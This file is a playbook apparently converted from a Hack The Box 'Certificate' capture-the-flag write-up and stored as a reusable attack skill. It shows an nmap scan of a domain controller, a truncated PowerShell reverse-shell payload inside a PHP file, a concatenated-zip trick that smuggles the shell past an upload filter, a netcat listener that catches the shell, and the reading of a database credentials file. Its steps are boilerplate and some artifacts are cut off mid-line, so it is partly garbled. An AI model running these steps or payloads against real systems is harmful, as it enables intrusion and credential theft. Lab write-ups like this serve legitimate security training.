---
id: challenge-nmap-cc3e5d
name: Nmap (b36ee4)
description: I think the most difficult part is the malicious compression used as a foothold. At the beginning, I couldn't imagine it would be like this. The user and root parts are very regular AD paths, nothing special.
category: misc
triggers: [nmap, ai_prompt_injection, ctf 11]
tools: [nmap, netcat, python, file, wireshark, hashcat, john, openssl, evil-winrm]
artifacts: [.zip, .pdf, .txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-dc3f66f487ee
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [crackmapexec, bloodhound]
---
# Nmap

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-dc3f66f487ee.json` (`TECH-A8424C243200C17B`)
**Source validation:** `imported`

## When to use

- Nmap
- ai_prompt_injection
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Nmap 7.95 scan initiated Mon Jul 21 14:14:51 2025 as: /usr/lib/nmap/nmap --privileged -sC -sV -Pn -oN ./nmap.txt {target_ip}
Nmap scan report for {target_ip}
Host is up (0.38s latency).
Not shown: 987 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Apache httpd 2.4.58 (OpenSSL/3.1.3 PHP/8.0.30)
|_http-server-header: Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.0.30
|_http-title: Did not follow redirect to http://certificate.htb/
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-07-21 12:15:35Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: certificate.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-07-21T12:17:18+00:00; -1h59m46s from scanner time.
| ssl-cert: Subject: commonName=DC01.certificate.htb
| Subject Alternative Name: othername: {target_ip}.{target_ip}.1:, DNS:DC01.certificate.htb
| Not valid before: 2024-11-04T03:14:54
|_Not valid after:  2025-11-04T03:14:54
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: certificate.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-07-21T12:17:17+00:00; -1h59m46s from scanner time.
| ssl-cert: Subject: commonName=DC01.certificate.htb
| Subject Alternative Name: othername: {target_ip}.{target_ip}.1:, DNS:DC01.certificate.htb
| Not valid before: 2024-11-04T03:14:54
|_Not valid after:  2025-11-04T03:14:54
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: certificate.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.certificate.htb
| Subject Alternative Name: othername: {target_ip}.{target_ip}.1:, DNS:DC01.certificate.htb
| Not valid before: 2024-11-04T03:14:54
|_Not valid after:  2025-11-04T03:14:54
|_ssl-date: 2025-07-21T12:17:18+00:00; -1h59m46s from scanner time.
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: certificate.htb0., Site: Default-First-Site-Name)
|_ssl-date: 2025-07-21T12:17:17+00:00; -1h59m46s from scanner time.
| ssl-cert: Subject: commonName=DC01.certificate.htb
| Subject Alternative Name: othername: {target_ip}.{target_ip}.1:, DNS:DC01.certificate.htb
| Not valid before: 2024-11-04T03:14:54
|_Not valid after:  2025-11-04T03:14:54
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: Hosts: certificate.htb, DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
| smb2-time:
|   date: 2025-07-21T12:16:29
|_  start_date: N/A
|_clock-skew: mean: -1h59m47s, deviation: 2s, medi
```

### 2. Documented command 2

Run the documented command 2 and inspect its output. Documented artifact: &1 | Out-String ); \$sendback2 = \$sendback + 'PS ' + (pwd).Path + '> '; \$sendbyte = ([text.encoding]::ASCII).GetBytes(\$sendback2); \$stream.Write(\$sendbyte,0,\$sendbyte.Length); \$stream.Flush()}; \$client.Close()\""); ?>

### 3. Documented command 3

Run the documented command 3 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/Certificate] └─$ mkdir malicious ┌──(wither㉿localhost)-[~/Templates/htb-labs/Certificate] └─$ mv shell.php malicious ┌──(wither㉿localhost)-[~/Templates/htb-labs/Certificate] └─$ zip head.zip test.pdf adding: test.pdf (deflated 15%) ┌──(wither㉿localhost)-[~/Templates/htb-labs/Certificate] └─$ zip -r tail.zip malicious adding: malicious/ (stored 0%) adding: malicious/shell.php (deflated 60%) ┌──(wither㉿localhost)-[~/Templates/htb-labs/Certificate] └─$ cat head.zip tail.zip > main.zip

### 4. Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** http://certificate.htb/static/uploads/8ad6b1453a685cd6a629959dcfb5039d/malicious/shell.php

### 5. Documented command 5

Run the documented command 5 and inspect its output. Documented artifact: ┌──(wither㉿localhost)-[~/Templates/htb-labs/Certificate] └─$ nc -lnvp 4444 listening on [any] 4444 ... connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 64149 whoami certificate\xamppuser PS C:\xampp\htdocs\certificate.htb\static\uploads\8ad6b1453a685cd6a629959dcfb5039d\malicious>

### 6. Documented command 6

Run the documented command 6 and inspect its output. Documented artifact: PS C:\xampp\htdocs\certificate.htb>type db.php PDO::ERRMODE_EXCEPTION, PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC, ]; $pdo = new PDO($dsn, $db_user, $db_passwd, $options); } catch (PDOException $e) { die('Database connection failed: ' . $e->getMessage()); } ?>

## Placeholders to review

`PORT`, `STATE`, `SERVICE`, `VERSION`, `PHP`, `RPC`, `DC01`, `HTTPAPI`, `SSDP`, `CPE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
